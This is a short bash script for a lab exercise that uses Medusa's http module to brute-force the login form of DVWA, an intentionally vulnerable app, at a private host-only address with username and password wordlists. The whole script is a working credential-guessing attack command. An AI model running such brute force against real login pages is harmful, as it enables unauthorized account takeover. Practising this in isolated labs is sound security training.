#!/usr/bin/env bash
#
# Scenario 2 - DVWA login form brute force with Medusa (http module)
# Lab only: isolated host-only network, intentionally vulnerable target.
#
set -euo pipefail

TARGET="192.168.56.101"
USERS="usuarios.txt"
PASSWORDS="senhas-pequena.txt"

# Medusa uses the response text to decide: if the FAIL string ("Login failed")
# is NOT found in the response, the login is treated as a success.
medusa -h "$TARGET" -U "$USERS" -P "$PASSWORDS" -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL:Login failed' -t 6

# See the options accepted by the http module:
#    medusa -M http -q
